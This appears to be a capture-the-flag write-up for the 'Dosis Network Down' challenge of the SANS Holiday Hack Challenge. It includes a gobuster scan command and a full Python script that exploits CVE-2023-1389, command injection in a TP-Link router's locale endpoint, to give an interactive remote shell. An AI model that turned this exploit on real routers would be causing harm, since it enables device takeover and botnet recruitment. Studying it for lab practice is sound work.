<img src="../images/DosisNetworkDownBanner.png"
	alt="Dosis Network Down Banner"
	style="display: block; margin: 0 auto"/>
	
<img src="../images/DosisNetworkDown.png"
	alt="Dosis Network Down"
	style="display: block; margin: 0 auto"/>
	
The Login Portal requires a password we don't have.  After too many failed attempts, the portal suggests we try the debug console.  I tried looking through the developer tools console and also fuzzing directories to look for the console, but had no luck.

<img src="../images/DosisNetworkDownDevTools.png"
	alt="Too many failed attempts"
	style="display: block; margin: 0 auto;
	width: 50%; height: auto"/>

```
$ gobuster dir -u https://dosis-network-down.holidayhackchallenge.com -w=/usr/share/wordlists/SecLists/Discovery/Web-Content/directory-list-2.3-big.txt -x php,html
```

The portal also provides information about the router:

<img src="../images/DosisNetworkDownLoginPortal.png"
	alt="Login Portal"
	style="display: block; margin: 0 auto;
	width: 75%; height: auto"/>

The hint suggests we look for vulnerabilites for this model.  This version of router appears to be vulnerable to [CVE-2023-1389](https://www.zerodayinitiative.com/blog/2023/4/21/tp-link-wan-side-vulnerability-cve-2023-1389-added-to-the-mirai-botnet-arsenal)

We can successfully gain RCE on the endpoint described in the blog post (I had to send the request twice in a row for the exploit to work, as noted in Voyag3r-Security's [exploit](https://github.com/Voyag3r-Security/CVE-2023-1389/blob/main/README.md):

I wrote my own script to execute commands remotely:

```
#!/usr/bin/python3
# CVE-2023-1389 Exploit
# By: Eucrates
# https://github.com/eucrates
# For the 2025 SANS Holiday Hack Challenge
# 2025.holidayhackchallenge.com
# Dosis Network Down
# inspired by https://github.com/Voyag3r-Security/CVE-2023-1389/blob/main/README.md
# N.b.: Sometimes a command will return "OK"; try running it again. As noted by
# Voyag3r, the request needs to be made twice in a row to be effective

import requests, urllib.parse, os, argparse, sys
from requests.packages.urllib3.exceptions import InsecureRequestWarning

if len(sys.argv) != 2:
    print("Usage: ptyhon3 exploit.py <url>")

address = sys.argv[1]

# Suppress warning for connecting to a router with a self-signed certificate
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

cmd = ""
# Send the first URL twice to send command output to /tmp/out. Sending twice is necessary for the attack
while cmd != "exit":
    cmd = input("$ ")
    url_command = f"https://{address}/cgi-bin/luci/;stok=/locale?form=country&operation&write&country=$({cmd})"
    r = requests.get(url_command, verify=False)
    r = requests.get(url_command, verify=False)
    print(r.text.strip('\n'))
```

We can now search the victim and find the router's password:

<img src="../images/DosisNetworkDownPwned.png"
	alt="Login Portal"
	style="display: block; margin: 0 auto;
	width: 75%; height: auto"/>
	
<h4 style="text-align: left;"><a href="IDORableBistro.md" style="text-decoration: none; color: red"</a><< IDORable Bistro</h4><h4 style="text-align: right;"><a href="RogueGnomeIdentityProvider.md" style="text-decoration: none; color: green"</a>Rogue Gnome Identity Provider >></h4>